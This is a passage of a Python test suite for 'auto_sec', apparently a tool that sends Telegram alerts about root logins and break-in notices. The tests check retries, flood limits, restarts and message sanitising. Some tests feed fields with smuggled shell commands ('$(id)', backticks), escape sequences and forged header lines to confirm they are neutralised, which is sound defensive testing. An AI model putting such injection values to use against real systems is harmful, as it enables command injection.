        self.assertIn("Not sent one by one (more than %d logins waited at once" % mod.ALERTS_MAX, self.lab.sent[0])
        self.assertIn(": %d alert(s)" % extra, self.lab.sent[0])
        self.assertIn("... and %d more (not listed)." % (extra - 15), self.lab.sent[0])
        self.assertEqual((s.state["alerts"], s.state["unsent"]["count"]), ([], 0))
        self.assertEqual("\n".join(self.lab.sent).count("root logged in over SSH with a PASSWORD"), mod.ALERTS_MAX)

    def test_an_odd_state_file_does_not_stop_the_sender(self):
        # written by another version, or cut short by a full disk: valid JSON in another shape
        with open(os.path.join(self.lab.state_dir, "state.json"), "w", encoding="utf-8") as fh:
            json.dump({"day": "x", "alerts": [{"user": 7}, "junk", {"t": "soon", "door": "ssh", "user": "root", "ready": "x"}],
                       "notices": [{"kind": 3}, {"kind": "text"}, "junk"], "unsent": {"count": "many", "lines": "none"},
                       "said": [1], "last_alive": "yesterday", "fail_since": None, "fail_why": 5, "day_from": []}, fh)
        s = self.lab.sender()
        self.lab.hook("login", "root", "281", tty="/dev/tty1")
        self.lab.journal("pam_open", "281", svc="login", user="root", byuid="0")
        self.lab.drain(s, 5)
        self.assertIn("root logged in on the console", "\n".join(self.lab.sent))
        self.assertEqual(s.state["alerts"], [])

    def test_a_stop_loses_no_login_that_was_already_taken(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4160", rhost="203.0.113.5")
        self.lab.step(s)            # taken out of the queue; it still waits for sshd's own line
        self.assertEqual(os.listdir(self.lab.queue), [])
        self.assertEqual(self.lab.sent, [])
        s.shutdown()                # the service is stopped at this moment ...
        s2 = self.lab.sender()      # ... and started again
        self.lab.drain(s2, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("root logged in over SSH", self.lab.sent[0])
        self.assertIn("from: 203.0.113.5", self.lab.sent[0])

    def test_alive_message(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4110", rhost="198.51.100.7")
        self.lab.journal("accepted", "4110", svc="sshd", user="root", method="publickey", fp=QUIET_FP)
        self.lab.hook("login", "root", "281", tty="/dev/ttyS0")
        self.lab.journal("pam_open", "281", svc="login", user="root", byuid="0")
        self.lab.journal("hook_fail", "4120", svc="sshd", why="caught signal 9")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertEqual(mod.main(["--root", self.lab.root, "alive"]), 0)
        mod.ROOT = self.lab.root
        before = self.lab.clock.t
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)
        text = self.lab.sent[1]
        self.assertEqual(text.split("\n")[0], "auto_sec alive: lab-host")
        self.assertIn("- logins that sent an alert: 1", text)
        self.assertIn("- quiet logins: 1", text)
        self.assertIn("- events from the login hook: 2; logins in the journal: 2", text)
        self.assertIn("the login hook failed or was cut off 1 time(s)", text)
        self.assertGreaterEqual(s.state["last_alive"], before)
        self.assertEqual(s.state["day"]["alerts"], 0)
        self.assertEqual(s.state["day_from"], s.state["last_alive"])

    def test_damaged_event_file_still_alerts(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4101", complete=False)
        self.lab.hook("", "", "", raw=b"")
        self.assertEqual(self.one(s), [])
        self.assertEqual(len(os.listdir(self.lab.queue)), 2)      # perhaps still being written
        self.lab.drain(s, 8)
        self.assertEqual(os.listdir(self.lab.queue), [])
        self.assertTrue(any("its record is incomplete" in t for t in self.lab.sent))

    def test_odd_values_cannot_shape_the_message(self):
        s = self.lab.sender()
        evil = "evil\"host\nauto_sec alive: lab-host\n$(id) `id` \x1b[31m" + "A" * 3000
        self.lab.hook("sshd", "ro\"ot\nx", "4101", rhost=evil, tty="/dev/pts/9\n")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        sent = self.one(s)
        self.assertEqual(len(sent), 1)
        lines = sent[0].split("\n")
        self.assertEqual(lines[0], "auto_sec login alert: lab-host")
        self.assertEqual(len([ln for ln in lines if ln.startswith("auto_sec alive")]), 0)
        self.assertTrue(all(32 <= ord(c) < 127 for ln in lines for c in ln))
        self.assertLess(len(sent[0]), 900)

    def test_sudo_arguments_are_not_sent(self):
        s = self.lab.sender()
        ev = mod.parse_sudo("  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/su - --pty SECRETVALUE")
        ev.update({"src": "journal", "app": "5310"})
        mod.write_event("j", ev)
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertNotIn("SECRETVALUE", self.lab.sent[0])

    def test_journal_only_mode_does_not_wait_for_a_hook(self):
        self.lab.write_conf("auditor", QUIET_FP, "false", "")
        s = self.lab.sender()
        self.lab.journal("accepted", "4150", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        sent = self.one(s)
        self.assertEqual(len(sent), 1)
        self.assertIn("seen by: journal", sent[0])
        self.assertNotIn("did not report", sent[0])
        self.assertEqual(s.state["day"]["journal_only"], 0)

    def test_checker_gone_is_said_once_an_hour(self):
        s = self.lab.sender()
        for _ in range(3):
            s.notice("checker_down", {"why": "auto-sec-check.timer is inactive"})
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("The checker that watches the watcher is not running: auto-sec-check.timer is inactive", self.lab.sent[0])
        self.lab.clock.t += 3601
        s.notice("checker_down", {"why": "auto-sec-check.timer is inactive"})
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)

    def test_checker_problem(self):
        now = time.time()
        up = now - 3600        # the service has been up for an hour
        check = os.path.join(self.lab.state_dir, "check.json")
        mod.write_json(check, {"last_run": now - 60})
        self.assertEqual(mod.checker_problem(now, up), "")
        with open(os.path.join(self.lab.root, "stub/states"), "w") as fh:
            fh.write("auto-sec-check.timer inactive\n")
        self.assertEqual(mod.checker_problem(now, up), "auto-sec-check.timer is inactive")
        # an install starts the timer after the services: a service that just started does not ask yet
        self.assertEqual(mod.checker_problem(now, now - 30), "")
        open(os.path.join(self.lab.root, "stub/states"), "w").close()
        mod.write_json(check, {"last_run": now - 3600})
        self.assertIn("the checker has not run since 20", mod.checker_problem(now, up))
        # after a boot the last run may be hours old, and the next one is 2 minutes away
        self.assertEqual(mod.checker_problem(now, now - 120), "")
        os.remove(check)
        self.assertEqual(mod.checker_problem(now, up), "the checker has not run since this service started")


class TestBreakin(Base):
    """What the sender does with the notices of the break-in watcher (auto-sec-breakin, 0.8)."""
    lab_args = {"breakin": "true"}

    def alive(self, s):
        """The daily message, as the sender writes it now."""
        self.assertEqual(mod.main(["--root", self.lab.root, "alive"]), 0)
        mod.ROOT = self.lab.root
        self.lab.drain(s, 3)
        self.assertTrue(self.lab.sent[-1].startswith("auto_sec alive: lab-host\n"), self.lab.sent[-1][:80])
        return self.lab.sent[-1].split("\n")

    def test_each_kind_of_notice_gets_its_first_line_and_the_watchers_text(self):
        s = self.lab.sender()
        times = []
        orig = self.lab.fake_send

        def send(text):
            times.append(self.lab.clock.t)
            return orig(text)
        s.send = send
        for tag, text, short in (("exec", EXEC_TEXT, EXEC_SHORT), ("place", PLACE_TEXT, PLACE_SHORT),
                                 ("recon", RECON_TEXT, RECON_SHORT), ("info", INFO_TEXT, INFO_SHORT)):
            self.lab.notice(tag, text, short)
        self.lab.drain(s, 6, tick=0.25)
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\n" + EXEC_TEXT,        # one notice in one message
                                         "auto_sec break-in alert: lab-host\n" + PLACE_TEXT,
                                         "auto_sec alert: lab-host\n" + RECON_TEXT,
                                         "auto_sec: lab-host\n" + INFO_TEXT])
        self.assertTrue(all(b - a >= mod.SEND_GAP - 0.01 for a, b in zip(times, times[1:])), times)
        self.assertEqual(os.listdir(self.lab.queue), [])
        d = s.state["day"]
        self.assertEqual((d["breakin"], d["recon"], d["bad_notice"], d["alerts"]), (2, 1, 0, 0))
        self.assertNotIn(TOKEN, "\n".join(self.lab.sent))

    def test_a_cage_notice_has_a_first_line_of_its_own_and_its_own_count(self):
        """the cage of a web app (0.10): "auto_sec cage alert", counted apart from the break-in alerts, a line in the daily message"""
        s = self.lab.sender()
        self.lab.notice("cage", CAGE_TEXT, CAGE_SHORT)
        self.lab.drain(s, 3)
        self.assertEqual(self.lab.sent, ["auto_sec cage alert: lab-host\n" + CAGE_TEXT])
        d = s.state["day"]
        self.assertEqual((d["cage"], d["breakin"], d["recon"], d["bad_notice"]), (1, 0, 0, 0))
        self.assertEqual(mod.hint_of("cage", "stop_unit", "auto-sec-cage-shop.service", "", "", 0, ""), None)
        lines = self.alive(s)
        self.assertIn("- messages about what the cage of a web app reported or refused: 1", lines)
        self.assertEqual(s.state["day"]["cage"], 0)                                    # a new day
        lines = self.alive(s)
        self.assertFalse([ln for ln in lines if "cage" in ln])                          # none: no line

    def test_the_event_file_of_a_notice(self):
        path = self.lab.notice("exec", "T" * 5000, "S" * 2000, why="W" * 2000)
        f, complete, _mtime = mod.parse_event(path)
        self.assertTrue(complete)
        self.assertEqual((f["v"], f["src"], f["kind"], f["tag"], f["ts"]), ("1", "notice", "breakin", "exec", str(int(self.lab.clock.t))))
        # only the text may be long
        self.assertEqual((f["text"], f["short"], f["why"]), ("T" * 3000, "S" * 1024, "W" * 1024))
        os.unlink(path)
        # this program's own way of writing an event knows the three new fields too
        self.assertTrue(mod.write_event("n", {"src": "notice", "kind": "breakin", "tag": "place", "short": "one line", "text": "two\nlines"}))
        (name,) = os.listdir(self.lab.queue)
        f, complete, _mtime = mod.parse_event(os.path.join(self.lab.queue, name))
        self.assertEqual((complete, f["tag"], f["short"], f["text"]), (True, "place", "one line", "two\nlines"))

    def test_a_break_in_notice_goes_before_a_waiting_login_alert_and_the_daily_message(self):
        s = self.lab.sender()
        self.lab.answers = [DOWN]                                       # a login alert waits ...
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertEqual((self.lab.sent, len(s.state["alerts"])), ([], 1))
        self.assertEqual(mod.main(["--root", self.lab.root, "alive"]), 0)   # ... and the daily message ...
        mod.ROOT = self.lab.root
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)                  # ... when a break-in notice comes
        self.lab.drain(s, 8)
        self.assertEqual(len(self.lab.sent), 3)
        self.assertEqual(self.lab.sent[0], "auto_sec break-in alert: lab-host\n" + EXEC_TEXT)
        self.assertIn("auto_sec login alert: lab-host\nroot logged in over SSH with a PASSWORD", self.lab.sent[1])
        self.assertTrue(self.lab.sent[2].startswith("auto_sec alive: lab-host\n"))

    def test_odd_notices_are_cut_or_dropped_and_never_stop_the_sender(self):
        s = self.lab.sender()
        self.lab.notice("exec", "")                                     # an empty text
        self.lab.notice("exec", " \n\n \n")                             # nothing a person can read
        self.lab.notice("exec", None)                                   # no text at all
        self.lab.notice("boom", "A notice with a tag this version does not know.")
        self.lab.notice(None, "A notice without a tag.")
        self.lab.notice("exec", "A kind of notice this version does not know.", kind="something-new")
        self.lab.step(s)
        self.assertEqual((self.lab.sent, s.state["breakins"], s.state["day"]["bad_notice"]), ([], [], 6))
        self.lab.notice("exec", "x", raw=b"")                           # an empty file
        self.lab.notice("exec", "x", raw=b"\xff\xfe=\0\0\0not an event\0")
        self.lab.drain(s, 6)
        # dropped and counted, and not taken for a login
        self.assertEqual((self.lab.sent, s.state["alerts"], s.state["day"]["bad_notice"]), ([], [], 8))
        self.assertEqual(os.listdir(self.lab.queue), [])
        evil = ('The service x.service started a command line:\n- sh -c "echo \x1b[31mred\x07"\tend\r\n'
                "- caf\xe9 \N{RIGHT-TO-LEFT OVERRIDE}   \n\n\n")
        self.lab.notice("exec", evil, EXEC_SHORT)                                               # control characters
        self.lab.notice("place", "\n".join("line %d" % i for i in range(200)), PLACE_SHORT)     # 200 lines
        self.lab.notice("recon", "auto_sec alive: lab-host\n" + "A" * 20000, RECON_SHORT)       # 20000 characters: too big a file
        s.notice("breakin", {"tag": "info", "text": "B" * 20000, "ts": "soon"})                 # the same, handed over directly
        self.lab.drain(s, 12)
        self.assertEqual(len(self.lab.sent), 4)
        for text in self.lab.sent:
            self.assertLessEqual(len(text), mod.MSG_MAX)
            self.assertLessEqual(len(text.split("\n")), 61)             # the first line and 60 of the notice
            self.assertTrue(all(32 <= ord(c) < 127 or c == "\n" for c in text), text[:300])
        self.assertIn('auto_sec break-in alert: lab-host\nThe service x.service started a command line:\n'
                      '- sh -c "echo ?[31mred?"?end?\n- caf? ?', self.lab.sent)
        cut = [t for t in self.lab.sent if t.startswith("auto_sec break-in alert: lab-host\nline 0\n")][0].split("\n")
        self.assertEqual((len(cut), cut[-2:]), (61, ["line 58", mod.CUT_LINE]))
        # whatever the text holds, the first line is the sender's
        self.assertIn("auto_sec alert: lab-host\nauto_sec alive: lab-host\n" + "A" * 2975, self.lab.sent)
        self.assertIn("auto_sec: lab-host\n" + "B" * (3000 - len(mod.CUT_LINE) - 1) + "\n" + mod.CUT_LINE, self.lab.sent)
        self.assertEqual(s.state["day"]["bad_notice"], 8)
        self.assertIn("- notices that could not be read and were dropped: 8", self.alive(s))
        # the one-line form: one line, 160 characters; without one, the time and the text's first line
        nt = mod.notice_item("exec", "First line.\nSecond line.", "one\nline\x1b[0m " + "S" * 500, 1795000000.0)
        self.assertEqual((nt["short"][:14], len(nt["short"])), ("one?line?[0m S", 160))
        self.assertEqual(mod.notice_item("exec", "First line.\nSecond line.", "", 1795000000.0)["short"], "11:06 UTC First line.")
        for tag, text in ((["exec"], "t"), ({"a": 1}, "t"), (5, "t"), (None, "t"), ("exec", 7), ("exec", None), ("exec", ["t"])):
            self.assertIsNone(mod.notice_item(tag, text, "", 0.0), (tag, text))

    def test_the_text_of_a_notice_is_cleaned_the_same_way_every_time(self):
        rnd = random.Random(8)
        alphabet = "ab \n\n\t\r\x00\x1b\x7f\xe9\N{RIGHT-TO-LEFT OVERRIDE}-:/\"'"
        for i in range(300):
            raw = "".join(rnd.choice(alphabet) for _ in range((0, 5, 80, 700, 2999, 3000, 3001, 9000)[i % 8]))
            out = mod.safe_text(raw)
            lines = out.split("\n")
            self.assertTrue(len(out) <= 3000 and len(lines) <= 60, (len(out), len(lines)))
            self.assertTrue(all(32 <= ord(c) < 127 or c == "\n" for c in out))
            self.assertTrue(out == out.strip("\n") and "\n\n\n" not in out and all(ln == ln.rstrip() for ln in lines))
            self.assertEqual(mod.safe_text(out), out)       # the state file is cleaned again when it is read
            if out and len(raw) > 3000:
                self.assertEqual(lines[-1], mod.CUT_LINE)   # a text that was longer says so
        self.assertEqual(mod.safe_text("one\n\n\n\ntwo  \n   \nthree\n"), "one\n\ntwo\n\nthree")
        self.assertEqual(mod.safe_text("\n".join("x" * 49 for _ in range(60))), "\n".join("x" * 49 for _ in range(60)))  # 60 lines, 2999 characters
        self.assertEqual(mod.safe_text("\n".join("x" for _ in range(61))).split("\n")[58:], ["x", mod.CUT_LINE])
        self.assertEqual(mod.safe_text("y" * 3001), "y" * (3000 - len(mod.CUT_LINE) - 1) + "\n" + mod.CUT_LINE)

    def test_telegram_down_for_11_minutes_the_whole_notice_still_goes_out_first(self):
        s = self.lab.sender()
        t0 = self.lab.clock.t
        self.lab.answers = [DOWN] * 1000
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)                  # a break-in notice and a login, in the same moment
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.drain(s, 660, tick=5)                                  # eleven minutes
        self.assertEqual(self.lab.sent, [])
        # the login alert was given up after ten minutes, as in 0.7: its one line is kept ...
        un = s.state["unsent"]
        self.assertEqual((s.state["alerts"], un["count"], un["lines"], un["breakin"]),
                         ([], 1, ["11:06 UTC root ssh from 203.0.113.5"], False))
        # ... the break-in notice was not: it waits with its whole text (the commands it shows)
        self.assertEqual([(n["tag"], n["text"], n["ready"]) for n in s.state["breakins"]], [("exec", EXEC_TEXT, t0)])
        self.assertEqual(s.state["day"]["lost"], 1)
        self.lab.answers = []                                           # Telegram is back
        self.lab.drain(s, 70, tick=1)
        # the whole notice first; it says that it is late; the login's line comes along
        self.assertEqual(self.lab.sent, [
            "auto_sec break-in alert: lab-host\n" + EXEC_TEXT + late(t0) + "\n\nNot sent earlier (Telegram could not be reached "
            "since %s): 1 alert(s)\n- 11:06 UTC root ssh from 203.0.113.5" % utc(t0)])
        self.assertEqual((s.state["breakins"], s.state["unsent"]["count"], s.state["fail_since"]), ([], 0, 0))

    def test_a_notice_that_goes_out_within_two_minutes_looks_as_always(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "HTTP 429", "retry": 120}]        # Telegram: "try again in 120 seconds"
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)
        self.lab.drain(s, 119.5, tick=0.5)
        self.assertEqual(self.lab.sent, [])
        self.lab.step(s, 0.5)                                           # 120 seconds after the sender took it: not late yet
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\n" + EXEC_TEXT])

    def test_a_notice_that_goes_out_late_says_so_in_its_last_line(self):
        s = self.lab.sender()
        t0 = self.lab.clock.t
        self.lab.answers = [{"error": "HTTP 429", "retry": 120.5}]
        for tag, text, short in (("exec", EXEC_TEXT, EXEC_SHORT), ("recon", RECON_TEXT, RECON_SHORT), ("info", INFO_TEXT, INFO_SHORT)):
            self.lab.notice(tag, text, short)
        self.lab.drain(s, 120, tick=0.5)
        self.assertEqual(self.lab.sent, [])
        self.lab.drain(s, 4, tick=0.5)                                  # half a second more than 120: late, whatever the notice is
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\n" + EXEC_TEXT + late(t0),
                                         "auto_sec alert: lab-host\n" + RECON_TEXT + late(t0),
                                         "auto_sec: lab-host\n" + INFO_TEXT + late(t0)])
        self.assertTrue(all(len(x) <= mod.MSG_MAX for x in self.lab.sent))

    def test_after_a_day_a_notice_is_kept_as_its_one_line_and_that_line_does_not_wait(self):
        s = self.lab.sender()
        t0 = self.lab.clock.t
        self.lab.answers = [DOWN] * 5000
        self.lab.notice("place", PLACE_TEXT, PLACE_SHORT)
        self.assertEqual((mod.BREAKIN_KEEP, mod.GIVE_UP), (86400, 600))   # a day for a break-in notice, 10 minutes for a login alert
        self.lab.drain(s, mod.BREAKIN_KEEP - 30, tick=30)
        left = len(self.lab.answers)
        self.assertTrue(3500 < left < 3600, left)                       # tried again all day, about once a minute
        self.assertEqual((self.lab.sent, len(s.state["breakins"]), s.state["unsent"]["count"]), ([], 1, 0))    # 30 s short of a day: whole
        self.lab.drain(s, 90, tick=30)                                  # longer than a day
        un = s.state["unsent"]
        self.assertEqual((s.state["breakins"], un["count"], un["lines"], un["since"], un["breakin"], un["flood_breakin"], un["flood"]),
                         ([], 1, [PLACE_SHORT], t0, True, False, False))
        self.assertEqual(s.state["day"]["lost"], 1)
        s.save()
        s = self.lab.sender()                                           # the sender starts again meanwhile
        left = len(self.lab.answers)
        self.lab.drain(s, 300, tick=5)
        self.assertEqual(self.lab.sent, [])
        self.assertTrue(left - 12 <= len(self.lab.answers) <= left - 5, left - len(self.lab.answers))   # it keeps trying, about once a minute
        self.lab.answers = []                                           # Telegram is back, and nothing else waits
        self.lab.drain(s, 70, tick=1)
        self.assertEqual(self.lab.sent, ["auto_sec alert: lab-host\nNot sent earlier (Telegram could not be reached since %s)"
                                         ": 1 alert(s)\n- %s" % (utc(t0), PLACE_SHORT)])
        self.assertEqual((s.state["unsent"]["count"], s.state["fail_since"]), (0, 0))
        self.lab.drain(s, 70, tick=1)
        self.assertEqual(len(self.lab.sent), 1)                         # said once

    def test_the_line_of_a_login_still_waits_for_the_next_message(self):
        # as in 0.7: only the line of a break-in notice goes out by itself
        s = self.lab.sender()
        self.lab.answers = [DOWN] * 1000
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.drain(s, 660, tick=5)
        self.assertEqual((s.state["alerts"], s.state["unsent"]["count"], s.state["unsent"]["breakin"]), ([], 1, False))
        left = len(self.lab.answers)
        self.lab.drain(s, 300, tick=5)
        self.assertEqual(len(self.lab.answers), left)                   # nothing is tried while only this line waits
        self.lab.answers = []                                           # Telegram is back
        self.lab.drain(s, 300, tick=5)
        self.assertEqual(self.lab.sent, [])
        self.lab.notice("info", INFO_TEXT, INFO_SHORT)                  # the next message, whatever it is, takes the line along
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertTrue(self.lab.sent[0].startswith(
            "auto_sec: lab-host\n" + INFO_TEXT + "\n\nNot sent earlier (Telegram could not be reached since "), self.lab.sent[0])
        self.assertTrue(self.lab.sent[0].endswith(": 1 alert(s)\n- 11:06 UTC root ssh from 203.0.113.5"), self.lab.sent[0])

    def test_more_than_50_notices_waiting_the_oldest_become_one_line_each(self):
        s = self.lab.sender()
        t0 = self.lab.clock.t
        self.lab.answers = [DOWN]
        extra = 10
        shorts = ["11:06 UTC break-in sign: unit-%02d.service started sh" % i for i in range(mod.BREAKINS_MAX + extra)]
        for i, short in enumerate(shorts):
            self.lab.notice("exec", "The service unit-%02d.service started a command line:\n- sh" % i, short)
        self.lab.step(s)
        self.assertEqual(self.lab.sent, [])
        self.assertEqual(len(s.state["breakins"]), mod.BREAKINS_MAX)    # what waits stays bounded ...
        un = s.state["unsent"]
        self.assertEqual((un["count"], un["lines"], un["flood_breakin"], un["breakin"], un["flood"]), (extra, shorts[:extra], True, True, False))
        self.assertEqual(s.state["day"]["breakin"], mod.BREAKINS_MAX + extra)       # ... and every notice is still counted
        s.save()
        self.assertLess(os.path.getsize(os.path.join(self.lab.state_dir, "state.json")), 200000)
        self.lab.drain(s, 90)
        self.assertEqual(len(self.lab.sent), mod.BREAKINS_MAX)
        self.assertEqual([t.split("\n")[1] for t in self.lab.sent],
                         ["The service unit-%02d.service started a command line:" % i for i in range(extra, mod.BREAKINS_MAX + extra)])
        self.assertIn("\n\nNot sent one by one (more than 50 break-in notices waited at once; the oldest from %s): %d alert(s)\n- %s\n"
                      % (utc(t0), extra, shorts[0]), self.lab.sent[0])
        self.assertTrue(all("- " + short in self.lab.sent[0] for short in shorts[:extra]))
        self.assertNotIn("Not sent", "\n".join(self.lab.sent[1:]))
        self.assertEqual((s.state["breakins"], s.state["unsent"]["count"], s.state["unsent"]["flood_breakin"]), ([], 0, False))
        # when logins flooded too, the list says both
        s.state["unsent"].update(count=3, since=t0, lines=["a", "b", "c"], flood=True, flood_breakin=True, breakin=True)
        self.assertIn("Not sent one by one (more than 200 logins and more than 50 break-in notices waited at once; the oldest from %s)"
                      ": 3 alert(s)" % utc(t0), s.compose()[0])

    def test_the_one_lines_of_break_in_notices_are_listed_first(self):
        # Only the first 15 lines of the list are shown. 20 logins and a break-in notice could not be sent: the
        # logins are kept as lines after 10 minutes, the notice after a day.
        s = self.lab.sender()
        self.lab.answers = [DOWN] * 5000
        for i in range(20):
            self.lab.hook("sshd", "root", str(4500 + i), rhost="203.0.113.5")
            self.lab.journal("accepted", str(4500 + i), svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)
        self.lab.drain(s, 900, tick=5)
        un = s.state["unsent"]
        self.assertEqual((un["count"], len(un["lines"]), un["breakin"], len(s.state["breakins"])), (20, 20, False, 1))
        self.lab.drain(s, mod.BREAKIN_KEEP, tick=30)
        un = s.state["unsent"]
        self.assertEqual((un["count"], un["lines"][0], len(un["lines"]), un["breakin"], s.state["breakins"]), (21, EXEC_SHORT, 21, True, []))
        self.lab.answers = []
        self.lab.drain(s, 70, tick=1)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn(": 21 alert(s)\n- %s\n- " % EXEC_SHORT, self.lab.sent[0])
        self.assertIn("... and 6 more (not listed).", self.lab.sent[0])

    def test_a_long_notice_and_a_long_list_never_make_a_message_too_long(self):
        s = self.lab.sender()
        t = self.lab.clock.t
        lines = ["%02d:00 UTC root ssh from %s" % (i, "h" * 60) for i in range(15)]
        s.state["unsent"].update(count=15, since=t - 900, lines=list(lines))     # 15 logins that could not be sent earlier
        long_text = "\n".join(["The service x.service started programs it never started before:"]
                              + ["- /usr/bin/prog-%03d %s" % (i, "a" * 60) for i in range(35)])
        self.assertTrue(2800 < len(long_text) <= 3000, len(long_text))
        self.lab.notice("exec", long_text, EXEC_SHORT)
        self.lab.drain(s, 5)
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\n" + long_text])       # no room for the list ...
        self.assertEqual(s.state["unsent"]["count"], 15)                                           # ... so it is kept
        self.lab.hook("login", "root", "281", tty="/dev/ttyS0")
        self.lab.journal("pam_open", "281", svc="login", user="root", byuid="0")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)                         # and comes with the next message that has room
        self.assertIn("root logged in on the console", self.lab.sent[1])
        self.assertTrue(all("\n- " + ln in self.lab.sent[1] for ln in lines))
        self.assertEqual(s.state["unsent"]["count"], 0)
        # with the line of a break-in notice in it, the list does not wait for another message
        s.state["unsent"].update(count=15, since=t - 900, lines=[PLACE_SHORT] + lines[:14], breakin=True)
        self.lab.notice("exec", long_text, EXEC_SHORT)
        self.lab.drain(s, 5)
        self.assertEqual(len(self.lab.sent), 4)
        self.assertEqual(self.lab.sent[2], "auto_sec break-in alert: lab-host\n" + long_text)
        self.assertTrue(self.lab.sent[3].startswith("auto_sec alert: lab-host\nNot sent earlier (Telegram could not be reached since "))
        self.assertIn(": 15 alert(s)\n- %s\n" % PLACE_SHORT, self.lab.sent[3])
        self.assertEqual(s.state["unsent"]["count"], 0)
        self.assertTrue(all(len(x) <= mod.MSG_MAX for x in self.lab.sent), [len(x) for x in self.lab.sent])
        # the longest notice there can be, with the longest host name and sent late, is still one message
        s = self.lab.sender()
        s.conf["host"] = "h" * 80
        s.notice("breakin", {"tag": "exec", "text": "\n".join("y" * 49 for _ in range(60)), "short": "s"})
        s.state["breakins"][0]["ready"] = t - 3600
        text, _n, kind, listed = s.compose()
        self.assertEqual((kind, listed, len(text) <= mod.MSG_MAX, len(text) > 3000), ("breakin", True, True, True))
        self.assertTrue(text.endswith("y" * 49 + late(t - 3600)), text[-120:])

    def test_whatever_telegram_does_every_notice_and_every_login_is_said_exactly_once(self):
        # Random runs. Notices and logins come at random times, also in floods; sends fail at random, also with
        # Telegram's "retry after"; the sender is stopped and started again; sometimes half a day goes by at once.
        # In the end Telegram works. Then what came in is what went out whole, plus the counts of the "not sent"
        # lists: nothing is lost or said twice.
        heads = ("auto_sec break-in alert: lab-host", "auto_sec alert: lab-host", "auto_sec: lab-host")
        for seed in range(8):
            rnd = random.Random(seed)
            lab = Lab(login_hook="false", breakin="true")
            self.addCleanup(lab.close)
            sent, down = [], [False, rnd.choice((0.0, 0.2, 0.6, 0.95))]

            def send(text):
                if down[0] or rnd.random() < down[1]:
                    return False, {"error": "URLError", "retry": rnd.choice((0, 0, 0, 7, 900))}
                sent.append(text)
                return True, len(sent)
            s = mod.Sender(mod.load_conf(), now=lab.clock, send=send)
            notices = logins = 0
            for _ in range(rnd.choice((150, 400))):
                r = rnd.random()
                if r < 0.10:
                    for _ in range(rnd.choice((1, 1, 1, 3, 70))):
                        notices += 1
                        text = "\n".join("notice %d line %d %s" % (notices, i, "x" * rnd.choice((0, 30, 70)))
                                         for i in range(rnd.choice((1, 2, 5, 40))))
                        lab.notice(rnd.choice(("exec", "place", "recon", "info")), text, "short %d" % notices)
                elif r < 0.18:
                    for _ in range(rnd.choice((1, 1, 2, 30, 230))):
                        logins += 1
                        lab.journal("accepted", str(100000 + logins), svc="sshd", user="root", method="password", rhost="203.0.113.5")
                elif r < 0.20:
                    down[0] = not down[0]
                elif r < 0.22:
                    s.shutdown()
                    s = mod.Sender(mod.load_conf(), now=lab.clock, send=send)
                elif r < 0.23:
                    lab.clock.t += 50000                                # more than half a day goes by: a notice can wait longer than a day
                lab.step(s, rnd.choice((0.2, 0.5, 1.5, 5, 30, 120)))
                if rnd.random() < 0.5:
                    s.save()
            down[:] = [False, 0.0]                                      # Telegram works from here on
            for _ in range(3000):
                lab.step(s, 1.0)
                if not (s.groups or s.state["breakins"] or s.state["alerts"] or s.state["unsent"]["breakin"]):
                    break
            whole = blocks = listed = 0
            for text in sent:
                lines = text.split("\n")
                whole += lines[0] in heads and not lines[1].startswith("Not sent")     # (not a list that went out by itself)
                blocks += text.count("root logged in over SSH with a PASSWORD")
                listed += sum(int(n) for n in re.findall(r"\): ([0-9]+) alert\(s\)\n", text))
                self.assertLessEqual(len(text), 4000, seed)
            left = s.state["unsent"]["count"]           # a list of logins only may still wait for the next message
            self.assertEqual((notices + logins, len(s.state["breakins"]) + len(s.state["alerts"]), s.state["day"]["bad_notice"]),
                             (whole + blocks + listed + left, 0, 0), "seed %d" % seed)
            lab.close()

    def test_a_waiting_notice_survives_a_restart_and_its_day_runs_on(self):
        s = self.lab.sender()
        t0 = self.lab.clock.t
        self.lab.answers = [DOWN] * 5000
        self.lab.notice("place", PLACE_TEXT, PLACE_SHORT)
        self.lab.drain(s, 3600, tick=30)
        s.save()
        s = self.lab.sender()                                           # the sender starts again after an hour
        self.assertEqual([(n["tag"], n["text"], n["short"], n["ready"]) for n in s.state["breakins"]],
                         [("place", PLACE_TEXT, PLACE_SHORT, t0)])
        self.lab.drain(s, mod.BREAKIN_KEEP - 3600 - 30, tick=30)
        self.assertEqual(len(s.state["breakins"]), 1)                   # 30 s short of a day since it began to wait
        self.lab.drain(s, 90, tick=30)
        self.assertEqual((s.state["breakins"], s.state["unsent"]["lines"]), ([], [PLACE_SHORT]))       # the day did not start again
